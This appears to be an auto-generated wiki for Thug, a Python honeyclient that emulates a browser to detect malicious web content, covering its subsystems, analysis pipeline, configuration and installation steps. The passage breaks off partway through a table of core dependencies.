# Page: Overview

# Overview

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.gitattributes](.gitattributes)
- [.github/workflows/codeql.yml](.github/workflows/codeql.yml)
- [.github/workflows/linux.yml](.github/workflows/linux.yml)
- [.github/workflows/osx.yml](.github/workflows/osx.yml)
- [.readthedocs.yaml](.readthedocs.yaml)
- [README.rst](README.rst)
- [docs/Makefile](docs/Makefile)
- [docs/make.bat](docs/make.bat)
- [docs/source/_static/.gitignore](docs/source/_static/.gitignore)
- [docs/source/api.rst](docs/source/api.rst)
- [docs/source/build.rst](docs/source/build.rst)
- [docs/source/conf.py](docs/source/conf.py)
- [docs/source/configuration.rst](docs/source/configuration.rst)
- [docs/source/docker.rst](docs/source/docker.rst)
- [docs/source/index.rst](docs/source/index.rst)
- [docs/source/intro.rst](docs/source/intro.rst)
- [docs/source/jshooks.rst](docs/source/jshooks.rst)
- [docs/source/logging.rst](docs/source/logging.rst)
- [docs/source/plugins.rst](docs/source/plugins.rst)
- [docs/source/requirements.txt](docs/source/requirements.txt)
- [docs/source/usage.rst](docs/source/usage.rst)
- [pyproject.toml](pyproject.toml)
- [tests/ThugAPI/test_ThugAPI.py](tests/ThugAPI/test_ThugAPI.py)
- [tests/ThugAPI/test_abstractmethod.py](tests/ThugAPI/test_abstractmethod.py)
- [tests/functional/test_asyncprefetch.py](tests/functional/test_asyncprefetch.py)
- [thug/Analysis/awis/__init__.py](thug/Analysis/awis/__init__.py)
- [thug/Logging/modules/ExploitGraph.py](thug/Logging/modules/ExploitGraph.py)
- [thug/ThugAPI/IThugAPI.py](thug/ThugAPI/IThugAPI.py)
- [thug/ThugAPI/ThugAPI.py](thug/ThugAPI/ThugAPI.py)
- [thug/ThugAPI/ThugOpts.py](thug/ThugAPI/ThugOpts.py)
- [thug/ThugAPI/abstractmethod.py](thug/ThugAPI/abstractmethod.py)
- [thug/__init__.py](thug/__init__.py)
- [thug/thug.py](thug/thug.py)
- [tools/README.md](tools/README.md)
- [tools/distributed/requirements.txt](tools/distributed/requirements.txt)
- [utils/requirements.txt](utils/requirements.txt)

</details>



This page introduces Thug, describes its purpose, and maps its major subsystems to the source code entities that implement them. It is intended as a starting point for understanding the codebase structure before reading the detailed pages for each subsystem. For installation steps, see [Getting Started](#2). For the programmatic API, see [ThugAPI](#3).

---

## What Is Thug?

Thug is a Python **low-interaction honeyclient** that mimics the behavior of a web browser to detect and record malicious web content. Instead of driving a real browser, it implements a DOM, a JavaScript engine, and a set of browser personalities entirely in Python and executes suspicious pages in a controlled environment.

The core use case is: given a URL or a local HTML/JS file, Thug fetches the content, simulates the browser loading and rendering it (executing all scripts, following redirects, resolving embedded resources), and records every exploit attempt, downloaded sample, and behavioral indicator it observes.

Key properties:

| Property | Detail |
|---|---|
| Current version | `6.19` (see [thug/__init__.py:6]()) |
| License | GNU GPL v2 |
| Python requirement | ≥ 3.10 |
| JavaScript engine | Google V8 via `STPyV8` ([thug/__init__.py:46-51]()) |
| Platforms | Linux, macOS |
| Entry point | `thug` CLI command → `thug/thug.py:main` |

Sources: [README.rst](), [pyproject.toml:9-38](), [thug/__init__.py:1-51]()

---

## Subsystem Map

The codebase is organized into eight distinct subsystems. The diagram below maps subsystem names to the primary Python modules and directories that implement them.

**Subsystem overview and code locations**

```mermaid
graph TD
    CLI["CLI\nthug/thug.py\nThug class"] --> API["ThugAPI\nthug/ThugAPI/ThugAPI.py\nThugAPI class"]
    API --> ENGINE["Core Engine\nthug/DOM/"]
    API --> BROWSER["Browser Emulation\nthug/DOM/Personality.py\nthug/DOM/W3C/\nthug/DOM/MIMEHandler.py\nthug/DOM/ActiveX/"]
    API --> CLASSIFY["Classification\nthug/Classifier/\nBaseClassifier subclasses"]
    API --> LOGGING["Logging\nthug/Logging/ThugLogging.py"]
    API --> ANALYSIS["Analysis Modules\nthug/Analysis/"]
    API --> PLUGINS["Plugin System\nthug/Plugins/ThugPlugins.py"]
    API --> EXTEN["Extensibility\nthug/conf/hooks/\nthug/ThugAPI/ThugOpts.py"]

    ENGINE --> DFT["DFT\nthug/DOM/DFT.py"]
    ENGINE --> WIN["Window\nthug/DOM/Window.py"]
    ENGINE --> HTTP["HTTPSession\nthug/DOM/HTTPSession.py"]
    ENGINE --> JSENG["JSEngine\nthug/DOM/JSEngine.py"]

    LOGGING --> MONGO["MongoDB\nthug/Logging/modules/MongoDB.py"]
    LOGGING --> ES["ElasticSearch\nthug/Logging/modules/ElasticSearch.py"]
    LOGGING --> JSON["JSON\nthug/Logging/modules/JSON.py"]
    LOGGING --> FILE["File\nthug/Logging/modules/File.py"]
```

Sources: [thug/thug.py:33-109](), [thug/ThugAPI/ThugAPI.py:64-566](), [thug/__init__.py:1-51]()

---

## Entry Points

There are two ways to invoke Thug:

### CLI (`thug` command)

The `thug` command is defined as an entry point in [pyproject.toml:108]() pointing to `thug/thug.py:main`. The `main` function calls `parse_args()` and then instantiates the `Thug` class, which subclasses `ThugAPI` and implements the required `analyze` abstract method.

```
thug [options] <url>
```

The `Thug` class in [thug/thug.py:33-109]() maps CLI arguments directly to `ThugAPI` setter methods via `do_parse_arg`, then calls `run_local` or `run_remote`.

### Python API

External tools subclass `ThugAPI` from `thug/ThugAPI/ThugAPI.py` and implement `analyze`. The interface contract is defined in `IThugAPI` ([thug/ThugAPI/IThugAPI.py]()).

```python
from thug.ThugAPI import ThugAPI

class MyTool(ThugAPI):
    def analyze(self):
        self.set_useragent('win7ie90')
        self.log_init(url)
        self.run_remote(url)
        self.log_event()
```

Sources: [thug/thug.py:112-583](), [thug/ThugAPI/ThugAPI.py:64-566](), [docs/source/api.rst:1-54]()

---

## Major Subsystems

### 1. Core Analysis Engine

The four classes that form the analysis core, all located in `thug/DOM/`:

| Class | File | Role |
|---|---|---|
| `DFT` | `thug/DOM/DFT.py` | Traverses the parsed DOM tree; dispatches per-tag handlers for `script`, `object`, `iframe`, `form`, `anchor`, `img`, `meta`, etc. |
| `Window` | `thug/DOM/Window.py` | Acts as the JavaScript global context (`window`); runs `evalScript`, manages `setTimeout`/`setInterval`, opens new windows for iframes |
| `HTTPSession` | `thug/DOM/HTTPSession.py` | Handles all outbound HTTP/HTTPS requests; applies browser headers from `Navigator`; follows redirects; logs connections |
| `JSEngine` | `thug/DOM/JSEngine.py` | Wraps the STPyV8/V8 engine; initializes the JS context and loads utility scripts (`thug.js`, `atob.js`, `storage.js`, etc.) |

These are orchestrated in `ThugAPI.__run`, which wraps `DFT(window).run()` inside a `Watchdog` timeout ([thug/ThugAPI/ThugAPI.py:464-471]()).

See page [4](#4) for full documentation of the core engine.

### 2. Browser Emulation Layer

Thug emulates specific browser/OS combinations via JSON personality profiles loaded by the `Personality` class. The emulation layer consists of:

- **`Personality`** (`thug/DOM/Personality.py`) — loads browser profile JSONs from `thug/conf/personalities/`, exposes `userAgent`, `platform`, `browserVersion`, and browser identity checks (`isIE`, `isChrome`, etc.)
- **W3C DOM** (`thug/DOM/W3C/`) — `HTMLDocument`, `Node`, `Element`, `EventTarget`, and related classes that implement the DOM specification
- **`MIMEHandler`** (`thug/DOM/MIMEHandler.py`) — dispatches fetched content to type-specific handlers (ZIP, RAR, JNLP, JSON, image, SVG, PDF)
- **ActiveX registry** (`thug/DOM/ActiveX/`) — emulates COM/ActiveX objects identifiable by CLSID (e.g., `MSXML2.XMLHTTP`, `WScript.Shell`, `Scripting.FileSystemObject`)

See page [5](#5) for full documentation.

### 3. Content Classification

YARA-based classifiers analyze fetched content and URLs. Each classifier subclasses `BaseClassifier`:

| Classifier class | File | Classifies |
|---|---|---|
| `HTMLClassifier` | `thug/Classifier/HTMLClassifier.py` | HTML page content |
| `JSClassifier` | `thug/Classifier/JSClassifier.py` | JavaScript code |
| `VBSClassifier` | `thug/Classifier/VBSClassifier.py` | VBScript code |
| `URLClassifier` | `thug/Classifier/URLClassifier.py` | URLs before fetching |
| `SampleClassifier` | `thug/Classifier/SampleClassifier.py` | Binary samples (PE, PDF, JAR, SWF) |
| `TextClassifier` | `thug/Classifier/TextClassifier.py` | Generic text content |
| `CookieClassifier` | `thug/Classifier/CookieClassifier.py` | HTTP cookies |
| `ImageClassifier` | `thug/Classifier/ImageClassifier.py` | Image content |

All eight are instantiated in `ThugAPI.__init_classifiers` ([thug/ThugAPI/ThugAPI.py:103-122]()).

See page [6](#6) for full documentation.

### 4. Logging Subsystem

`ThugLogging` (`thug/Logging/ThugLogging.py`) is the aggregator that dispatches recorded events to all enabled backends. Backends are enabled through `ThugOpts` flags:

| Backend | Flag | Module |
|---|---|---|
| MongoDB | default (via `thug.conf`) | `thug/Logging/modules/MongoDB.py` |
| ElasticSearch | `elasticsearch_logging` | `thug/Logging/modules/ElasticSearch.py` |
| JSON | `json_logging` | `thug/Logging/modules/JSON.py` |
| Flat files | `file_logging` | `thug/Logging/modules/File.py` |

Data types logged: behaviors, connections, exploits, code snippets, samples, certificates, classifier matches, cookies, favicons, screenshots, AWIS reports, HoneyAgent reports, exploit graphs.

See page [7](#7) for full documentation.

### 5. Analysis Modules

Specialized modules invoked during or after the main analysis, located in `thug/Analysis/`:

| Module | Purpose |
|---|---|
| Shellcode (`thug/Analysis/shellcode/`) | Detects shellcode in content via `pylibemu` and optionally `speakeasy`; extracts URLs from `URLDownloadToFile` / `WinExec` calls |
| HoneyAgent (`thug/Analysis/honeyagent/`) | Submits Java applet JARs to a remote HoneyAgent sandbox for behavioral analysis |
| Screenshot (`thug/Analysis/screenshot/`) | Renders pages to PDF via `weasyprint`; optionally OCRs images via `pytesseract` |
| AWIS (`thug/Analysis/awis/`) | Queries Alexa Web Information Service for domain intelligence |
| Favicon (`thug/Analysis/favicon/`) | Computes `dhash` of page favicons for fingerprinting |
| ContextAnalyzer | Environment-specific behavioral checks |

See page [8](#8) for full documentation.

### 6. Extensibility

Three mechanisms extend Thug without modifying core code:

- **Python Plugins** (`thug/Plugins/ThugPlugins.py`) — pre/post-analysis hooks loaded from `thug/conf/plugins/` using a `PRE-<name>-<priority>` / `POST-<name>-<priority>` directory naming convention. The `IPlugin` interface requires a `run(thug, log)` method.
- **JavaScript Hooks** (`thug/conf/hooks/`) — JS files loaded into the V8 context before page execution; executed in alphabetical filename order.
- **PyHooks** — runtime callable overrides registered via `ThugAPI.register_pyhook`; used to extend `MIMEHandler` and other components without subclassing.

See page [9](#9) for full documentation.

---

## Analysis Pipeline

The following diagram shows the sequential data flow for a single URL analysis, from input to log storage.

**Single-URL analysis pipeline**

```mermaid
flowchart TD
    INPUT["URL or local file\nCLI arg or ThugAPI.run_remote/run_local"] --> INIT["ThugAPI.log_init\nThugLogging.set_basedir"]
    INIT --> PLUGINS_PRE["ThugPlugins PRE_ANALYSIS_PLUGINS\nThugPlugins class"]
    PLUGINS_PRE --> CLASSIFY_URL["URLClassifier.classify\nfilter and tag URL"]
    CLASSIFY_URL --> SESSION["HTTPSession.__init__\nbuild session with Navigator headers"]
    SESSION --> FETCH["HTTPSession.fetch\nHTTP GET"]
    FETCH --> REDIRECT{"Redirect?\n301/302/meta-refresh"}
    REDIRECT -->|"yes"| LOG_CONN["log_connection\nlog_redirect"]
    LOG_CONN --> FETCH
    REDIRECT -->|"no"| PARSE["w3c.parseString\nparse HTML to DOM"]
    PARSE --> CLASSIFY_HTML["HTMLClassifier.classify\napply YARA rules"]
    CLASSIFY_HTML --> WINDOW["Window.__init__\nset up JS global context"]
    WINDOW --> DFT_RUN["DFT.run\ntraverse DOM tree"]
    DFT_RUN --> SCRIPT["handle script tag\nWindow.evalScript via JSEngine"]
    DFT_RUN --> OBJECT["handle object/embed/applet\nActiveX or plugin emulation"]
    DFT_RUN --> ANCHOR["handle anchor/form/iframe\nHTTPSession.fetch recursively"]
    SCRIPT --> CLASSIFY_JS["JSClassifier.classify\nJSInspector interception"]
    OBJECT --> SHELLCODE["Shellcode.check_shellcodes\npylibemu / speakeasy"]
    OBJECT --> HONEYAGENT["HoneyAgent.analyze\nremote JAR sandbox"]
    DFT_RUN --> DONE["Analysis complete"]
    DONE --> PLUGINS_POST["ThugPlugins POST_ANALYSIS_PLUGINS"]
    PLUGINS_POST --> LOG_EVENT["ThugAPI.log_event\nThugLogging dispatch to backends"]
    LOG_EVENT --> MONGO["MongoDB\nThugLogging/modules/MongoDB.py"]
    LOG_EVENT --> ES["ElasticSearch\nThugLogging/modules/ElasticSearch.py"]
    LOG_EVENT --> JSONFILE["JSON file\nThugLogging/modules/JSON.py"]
    LOG_EVENT --> FILELOG["Flat files\nThugLogging/modules/File.py"]
```

Sources: [thug/ThugAPI/ThugAPI.py:464-566](), [thug/thug.py:69-109]()

---

## Configuration Path Resolution

At startup, `thug/__init__.py` resolves the configuration directory in order of decreasing precedence:

```
1. /etc/thug/              (global, highest priority)
2. <user_config_dir>/thug/ (per-user, via appdirs)
3. thug/conf/              (package default, always present)
```

The resolved path is stored in `thug.__configuration_path__` and used by all subsystems to locate personality JSON files, YARA rules, scripts, plugins, and hooks ([thug/__init__.py:10-25]()).

Sources: [thug/__init__.py:10-51](), [docs/source/configuration.rst:1-40]()

---

## Optional Dependency Groups

[pyproject.toml:72-93]() defines four optional dependency groups that gate certain features:

| Extra | Packages | Enables |
|---|---|---|
| `elasticsearch` | `elasticsearch` | ElasticSearch logging backend |
| `exploitgraph` | `pygraphviz` | `ExploitGraph` network graph generation |
| `image` | `pytesseract`, `weasyprint` | Screenshot capture and image OCR |
| `shellcode` | `speakeasy-emulator` | Windows PE shellcode emulation in `speakeasy` |

Install all of these for the full test suite with `pip install 'thug[elasticsearch,exploitgraph,image]'`.

Sources: [pyproject.toml:72-105]()

---

## Key Globals and the `log` Object

Thug uses the Python `logging` module in an unconventional way: the `log` logger object (named `"Thug"`) is also used as a **shared state carrier** throughout the codebase. Subsystem singletons are attached as attributes on `log` at initialization time:

| Attribute | Type | Set in |
|---|---|---|
| `log.ThugOpts` | `ThugOpts` | `ThugAPI.__init_core` |
| `log.ThugVulnModules` | `ThugVulnModules` | `ThugAPI.__init_core` |
| `log.JSEngine` | `JSEngine` | `ThugAPI.__init_jsengine` |
| `log.MIMEHandler` | `MIMEHandler` | `ThugAPI.__init_core` |
| `log.HTMLClassifier` | `HTMLClassifier` | `ThugAPI.__init_classifiers` |
| `log.URLClassifier` | `URLClassifier` | `ThugAPI.__init_classifiers` |
| `log.ThugLogging` | `ThugLogging` | `ThugAPI.log_init` |
| `log.HTTPSession` | `HTTPSession` | `ThugAPI.run_remote` / `run_local` |

This pattern means that any module that imports `logging.getLogger("Thug")` can access the shared session state without explicit dependency injection.

Sources: [thug/ThugAPI/ThugAPI.py:60-128](), [thug/ThugAPI/ThugAPI.py:358-361]()

---

# Page: Getting Started

# Getting Started

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.gitattributes](.gitattributes)
- [.github/workflows/codeql.yml](.github/workflows/codeql.yml)
- [.github/workflows/linux.yml](.github/workflows/linux.yml)
- [.github/workflows/osx.yml](.github/workflows/osx.yml)
- [.gitignore](.gitignore)
- [.readthedocs.yaml](.readthedocs.yaml)
- [README.rst](README.rst)
- [docs/Makefile](docs/Makefile)
- [docs/make.bat](docs/make.bat)
- [docs/source/_static/.gitignore](docs/source/_static/.gitignore)
- [docs/source/build.rst](docs/source/build.rst)
- [docs/source/conf.py](docs/source/conf.py)
- [docs/source/configuration.rst](docs/source/configuration.rst)
- [docs/source/docker.rst](docs/source/docker.rst)
- [docs/source/index.rst](docs/source/index.rst)
- [docs/source/intro.rst](docs/source/intro.rst)
- [docs/source/jshooks.rst](docs/source/jshooks.rst)
- [docs/source/logging.rst](docs/source/logging.rst)
- [docs/source/plugins.rst](docs/source/plugins.rst)
- [docs/source/requirements.txt](docs/source/requirements.txt)
- [docs/source/usage.rst](docs/source/usage.rst)
- [pyproject.toml](pyproject.toml)
- [tests/Logging/__init__.py](tests/Logging/__init__.py)
- [tests/__init__.py](tests/__init__.py)
- [tests/functional/test_asyncprefetch.py](tests/functional/test_asyncprefetch.py)
- [tests/test_files/thug.conf](tests/test_files/thug.conf)
- [thug/Analysis/awis/__init__.py](thug/Analysis/awis/__init__.py)
- [thug/Logging/modules/ExploitGraph.py](thug/Logging/modules/ExploitGraph.py)
- [thug/__init__.py](thug/__init__.py)
- [thug/conf/thug.conf](thug/conf/thug.conf)
- [tools/README.md](tools/README.md)
- [tools/distributed/requirements.txt](tools/distributed/requirements.txt)
- [utils/requirements.txt](utils/requirements.txt)

</details>



This page guides a new user through installing Thug, setting up its configuration, and running a first analysis. It covers the installation method, dependency groups, the configuration file, and the two primary entry points: the `thug` CLI command and the `ThugAPI` Python class.

For detailed documentation of all CLI flags, see [Command-Line Usage](#2.3). For programmatic use of Thug in your own Python code, see [ThugAPI](#3).

---

## Overview

Thug is a Python package that runs on **Linux** and **macOS** and requires **Python 3.10 or later**. The core analysis engine is backed by Google V8 (via the `STPyV8` binding) for JavaScript execution, and `libemu` (via `pylibemu`) for shellcode detection. Both are required for full functionality.

The diagram below shows how installation, configuration, and the first run relate to the rest of the system.

**Diagram: Getting Started Flow**

```mermaid
flowchart TD
    INSTALL["pip install thug"]
    CONF["thug/conf/thug.conf\n(package default)"]
    USER_CONF["/home/user/.config/thug/\n(user override)"]
    GLOBAL_CONF["/etc/thug/\n(global override)"]
    CLI["thug CLI\nthug/thug.py"]
    API["ThugAPI\nthug/ThugAPI/ThugAPI.py"]
    ANALYSIS["Analysis Run\nrun_remote / run_local"]

    INSTALL --> CONF
    USER_CONF -->|"overrides"| CONF
    GLOBAL_CONF -->|"overrides"| USER_CONF
    CONF --> CLI
    CONF --> API
    CLI --> ANALYSIS
    API --> ANALYSIS
```

Sources: [thug/__init__.py:1-52](), [pyproject.toml:1-108]()

---

## Installation

### Base Installation

Install Thug from PyPI using pip:

```
pip install thug
```

If `ssdeep` fails to build during installation, set the `BUILD_LIB` environment variable first:

```
BUILD_LIB=1 pip install thug
```

To install from source:

```
cd thug
pip install .
```

The `thug` command is registered as a script entry point via `pyproject.toml`:

[pyproject.toml:107-108]()

### Python Version Support

| Python Version | Supported |
|---|---|
| 3.10 | ✓ |
| 3.11 | ✓ |
| 3.12 | ✓ |
| 3.13 | ✓ |
| 3.14 | ✓ |
| 3.9 and below | ✗ (last supported by Thug 6.18) |

### Optional Dependency Groups

Thug defines four optional extras in [pyproject.toml:72-88]():

| Extra | Install command | What it adds |
|---|---|---|
| `elasticsearch` | `pip install 'thug[elasticsearch]'` | `elasticsearch` Python client |
| `exploitgraph` | `pip install 'thug[exploitgraph]'` | `pygraphviz` for analysis network graphs |
| `image` | `pip install 'thug[image]'` | `pytesseract` (OCR) + `weasyprint` (screenshots) |
| `shellcode` | `pip install 'thug[shellcode]'` | `speakeasy-emulator` for Windows shellcode |

To install all extras used in testing:

```
pip install 'thug[elasticsearch,exploitgraph,image]'
```

### System-Level Dependencies

These must be installed via your system package manager before or alongside Thug:

| Dependency | Purpose | Required |
|---|---|---|
| `libemu` | Shellcode detection via `pylibemu` | Yes (for shellcode analysis) |
| `graphviz` | Exploit graph rendering | Only with `exploitgraph` extra |
| `tesseract-ocr` | OCR image processing | Only with `image` extra |
| `libfuzzy-dev` / `libmagic` | ssdeep / file type detection | Yes |
| `unrar` | RAR archive handling | Optional |

**Linux (Ubuntu/Debian):**
```
sudo apt-get install libfuzzy-dev graphviz libgraphviz-dev tesseract-ocr unrar libmagic1
```

**macOS (Homebrew):**
```
brew install graphviz tesseract libmagic
```

**Building `libemu` from source** (required on both platforms):
```
git clone https://github.com/buffer/libemu.git
cd libemu
autoreconf -v -i
./configure
sudo make install
```

Sources: [.github/workflows/linux.yml:26-38](), [.github/workflows/osx.yml:26-40](), [pyproject.toml:39-88]()

---

## Configuration

### Configuration Path Precedence

At startup, Thug resolves its configuration directory in the following order. The first path that exists on disk wins:

```mermaid
flowchart LR
    A["/etc/thug/"] -->|"exists?"| B["Use global config"]
    A -->|"missing"| C["~/.config/thug/\nor platform equivalent"]
    C -->|"exists?"| D["Use user config"]
    C -->|"missing"| E["thug/conf/\n(package default)"]
```

This logic is implemented in [thug/__init__.py:10-19]().

| Priority | Path | Variable |
|---|---|---|
| 1 (highest) | `/etc/thug/` | `__global_configuration_path__` |
| 2 | `~/.config/thug/` (Linux) or `~/Library/Application Support/thug/` (macOS) | `__user_configuration_path__` |
| 3 (fallback) | `thug/conf/` inside the installed package | `__package_configuration_path__` |

The active path is stored in `__configuration_path__` and is used to derive all sub-paths: `__personalities_path__`, `__rules_path__`, `__scripts_path__`, `__plugins_path__`, and `__hooks_path__`.

To create a user-level custom configuration, copy the package defaults:

```
# Linux
mkdir -p ~/.config/thug
cp -R $(python -c "import thug; print(thug.__package_configuration_path__)") ~/.config/thug/
```

To create a global configuration (as done in CI):

```
sudo mkdir -p /etc/thug/
sudo cp -R thug/conf/* /etc/thug/
```

Sources: [thug/__init__.py:10-26](), [.github/workflows/linux.yml:43-46](), [docs/source/configuration.rst:1-39]()

### The `thug.conf` File

The default configuration file is at [thug/conf/thug.conf:1-27](). It is an INI-format file with the following sections:

```ini
[jsengine]
engine:    v8

[json]
enable:    true

[mongodb]
enable:    false
host:      mongodb://localhost:27018

[elasticsearch]
enable:    false
url:       http://192.168.56.101:9200
index:     thug

[honeyagent]
enable:    false
scanurl:

[awis]
enable:    false
apikey:
secretkey:
```

| Section | Key | Default | Description |
|---|---|---|---|
| `jsengine` | `engine` | `v8` | JavaScript engine selection |
| `json` | `enable` | `true` | Enable JSON logging output |
| `mongodb` | `enable` | `false` | Enable MongoDB persistence |
| `mongodb` | `host` | `mongodb://localhost:27018` | MongoDB connection URI |
| `elasticsearch` | `enable` | `false` | Enable ElasticSearch logging |
| `elasticsearch` | `url` | `http://192.168.56.101:9200` | ElasticSearch endpoint |
| `elasticsearch` | `index` | `thug` | ElasticSearch index name |
| `honeyagent` | `enable` | `false` | Submit Java applets to HoneyAgent |
| `honeyagent` | `scanurl` | _(empty)_ | HoneyAgent daemon URL |
| `awis` | `enable` | `false` | Enable Alexa Web Information Service |
| `awis` | `apikey` | _(empty)_ | AWIS API key |
| `awis` | `secretkey` | _(empty)_ | AWIS secret key |

For full details on configuration sections, see [Configuration](#2.2). For logging modes, see [Logging System](#7).

Sources: [thug/conf/thug.conf:1-27]()

---

## Running Your First Analysis

### How Entry Points Map to Code

**Diagram: Entry Point to Code Entity Map**

```mermaid
flowchart TD
    CMD["thug command\n(shell)"]
    MAIN["thug.thug:main\n(pyproject.toml entry_point)"]
    THUGCLS["class Thug\nthug/thug.py"]
    THUGAPI["class ThugAPI\nthug/ThugAPI/ThugAPI.py"]
    RUN_REMOTE["ThugAPI.run_remote(url)"]
    RUN_LOCAL["ThugAPI.run_local(url)"]
    LOG_INIT["ThugAPI.log_init(url)"]

    CMD --> MAIN
    MAIN --> THUGCLS
    THUGCLS -->|"inherits"| THUGAPI
    THUGAPI --> LOG_INIT
    THUGAPI --> RUN_REMOTE
    THUGAPI --> RUN_LOCAL
```

Sources: [pyproject.toml:107-108](), [thug/__init__.py:1-52]()

### Analyzing a Remote URL

```
thug "http://example.com/suspicious-page.html"
```

With no options, Thug uses the default browser personality `winxpie60` (Internet Explorer 6.0 on Windows XP).

To select a different browser personality, use `-u`:

```
thug -u win7ie90 "http://example.com/suspicious-page.html"
```

To list all available personalities:

```
thug --list-ua
```

### Analyzing a Local File

Use `-l` to analyze a locally saved HTML file without fetching external resources from the network in the initial page load:

```
thug -l /path/to/suspicious.html
```

Use `-x` (local no-fetch) to additionally prevent Thug from making any remote network requests while processing the page:

```
thug -x /path/to/suspicious.html
```

### Enabling Logging Output

By default, Thug logs to the console. To persist results, enable one or more logging modes:

| Flag | Mode | Notes |
|---|---|---|
| `-F` | File logging | Writes files to disk by MIME type |
| `-Z` | JSON logging | Writes a single JSON report |
| `-G` | ElasticSearch logging | Requires `elasticsearch` extra and running instance |
| _(default)_ | MongoDB logging | Requires MongoDB; silently skipped if unavailable |

Example — analyze a remote URL with JSON logging enabled:

```
thug -Z "http://example.com/page.html"
```

Example — analyze a local file with file logging and verbose output:

```
thug -l -F -v /path/to/suspicious.html
```

### What Happens During a Run

**Diagram: Analysis Session Flow**

```mermaid
sequenceDiagram
    participant CLI as "thug CLI"
    participant API as "ThugAPI"
    participant LOG as "ThugLogging"
    participant WIN as "Window"
    participant DFT as "DFT"
    participant HTTP as "HTTPSession"

    CLI->>API: "run_remote(url) or run_local(url)"
    API->>LOG: "log_init(url)"
    API->>WIN: "create Window with personality"
    WIN->>HTTP: "fetch initial URL"
    HTTP-->>WIN: "HTML content"
    WIN->>DFT: "run_dft(document)"
    DFT->>DFT: "traverse DOM tags (script, object, iframe, ...)"
    DFT->>HTTP: "fetch linked resources"
    HTTP-->>DFT: "JS/SWF/JAR/PDF content"
    DFT->>LOG: "log behaviors, exploits, classifiers"
    API->>LOG: "finalize logs"
```

Sources: [docs/source/usage.rst:1-50](), [thug/__init__.py:1-52]()

---

## Verifying the Installation

After installing, confirm the version and available personalities:

```
thug --version
thug --list-ua
```

Confirm the JavaScript engine is detected at import time. The `__jsengine__` and `__jsengine_version__` variables in [thug/__init__.py:45-51]() are set when `STPyV8` is importable. If V8 is not available, JavaScript execution will not function.

A minimal smoke test against a local file:

```
echo '<html><body><script>document.write("ok");</script></body></html>' > /tmp/test.html
thug -l /tmp/test.html
```

Expected output includes the HTTP/local connection log and exits without error.

---

## Next Steps

| Topic | Page |
|---|---|
| All CLI flags in detail | [Command-Line Usage](#2.3) |
| Configuration file reference | [Configuration](#2.2) |
| Using Thug as a Python library | [ThugAPI](#3) |
| Browser personality selection | [Browser Personalities](#5.1) |
| Logging backends (MongoDB, JSON, ES) | [Logging System](#7) |
| Writing plugins and hooks | [Extensibility](#9) |

---

# Page: Installation and Dependencies

# Installation and Dependencies

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/workflows/codeql.yml](.github/workflows/codeql.yml)
- [.github/workflows/linux.yml](.github/workflows/linux.yml)
- [.github/workflows/osx.yml](.github/workflows/osx.yml)
- [.gitignore](.gitignore)
- [docs/source/build.rst](docs/source/build.rst)
- [pyproject.toml](pyproject.toml)
- [tests/Logging/__init__.py](tests/Logging/__init__.py)
- [tests/__init__.py](tests/__init__.py)
- [tests/functional/test_asyncprefetch.py](tests/functional/test_asyncprefetch.py)
- [tests/test_files/thug.conf](tests/test_files/thug.conf)
- [thug/Logging/modules/ExploitGraph.py](thug/Logging/modules/ExploitGraph.py)
- [thug/conf/thug.conf](thug/conf/thug.conf)
- [tools/distributed/requirements.txt](tools/distributed/requirements.txt)
- [tox.ini](tox.ini)
- [utils/requirements.txt](utils/requirements.txt)

</details>



This page covers how to install Thug, what Python versions are supported, which system-level packages must be present before installation, and what each optional dependency group provides. For information about configuring Thug after installation, see [Configuration](#2.2). For running your first analysis, see [Command-Line Usage](#2.3).

---

## Python Version Requirements

Thug requires **Python 3.10 or later**. The supported version matrix is tested across Python 3.10 through 3.14 via tox and GitHub Actions.

| Python Version | Supported |
|---|---|
| 3.10 | ✓ |
| 3.11 | ✓ |
| 3.12 | ✓ |
| 3.13 | ✓ |
| 3.14 | ✓ |
| < 3.10 | ✗ |

The `requires-python` constraint is declared in [pyproject.toml:20]().

Sources: [pyproject.toml:20](), [tox.ini:2]()

---

## System-Level Requirements

Several dependencies are native libraries that must be installed at the OS level before `pip install thug` will succeed.

### Required System Libraries

| Library | Purpose | Linux (apt) | macOS (brew) |
|---|---|---|---|
| `libfuzzy` / `ssdeep` | Fuzzy hashing via `ssdeep` Python package | `libfuzzy-dev` | via `BUILD_LIB=1` pip flag |
| `libmagic` | File type detection via `python-magic` | included in `build-essential` | `libmagic` |
| `libemu` | Shellcode emulation via `pylibemu` | built from source | built from source |

### Optional System Libraries

| Library | Purpose | Linux (apt) | macOS (brew) |
|---|---|---|---|
| `graphviz` + `libgraphviz-dev` | Exploit graph rendering (requires `exploitgraph` extra) | `graphviz libgraphviz-dev` | `graphviz` |
| `tesseract-ocr` | Image OCR (requires `image` extra) | `tesseract-ocr` | `tesseract` |
| `unrar` | RAR archive extraction | `unrar` | via brew |
| `xfonts-base`, `xfonts-75dpi` | Font support for weasyprint PDF rendering | `xfonts-base xfonts-75dpi` | n/a |

Sources: [.github/workflows/linux.yml:26-28](), [.github/workflows/osx.yml:27-28]()

### Installing libemu

`libemu` is not available as a standard distribution package and must be built from source. Thug's CI does this as follows:

```sh
git clone https://github.com/buffer/libemu.git
cd libemu
autoreconf -v -i
./configure
sudo make install
sudo ldconfig   # Linux only
```

`pylibemu` (a core Thug dependency) wraps `libemu` for shellcode detection. Without `libemu` installed, `pylibemu` will fail to install.

Sources: [.github/workflows/linux.yml:31-38](), [.github/workflows/osx.yml:33-40]()

---

## JavaScript Engine: STPyV8

Thug uses [STPyV8](https://github.com/cloudflare/stpyv8/) as its JavaScript execution engine, which embeds Google's V8 engine. STPyV8 is declared as a core dependency (`stpyv8==13.1.201.22`) and is installed automatically via `pip`. No manual V8 build is required for Python 3.10+.

Sources: [pyproject.toml:61](), [docs/source/build.rst:30-46]()

---

## Installing Thug

### Standard Installation

```sh
pip install thug
```

### From Source

```sh
git clone https://github.com/buffer/thug.git
cd thug
pip install .
```

### ssdeep Build Note

If `ssdeep` fails to build (it requires the native `libfuzzy` headers), set the `BUILD_LIB` environment variable:

```sh
BUILD_LIB=1 pip install thug
```

Sources: [docs/source/build.rst:107-131](), [.github/workflows/osx.yml:30-31]()

---

## Core Dependencies

These packages are installed automatically with every `pip install thug`. They are declared in the `[project] dependencies` list in [pyproject.toml:39-64]().

| Package | Version Pinned | Role |
|---|---|---|
| `stpyv8` | 13.1.201.22 | JavaScript execution (V8 engine wrapper) |
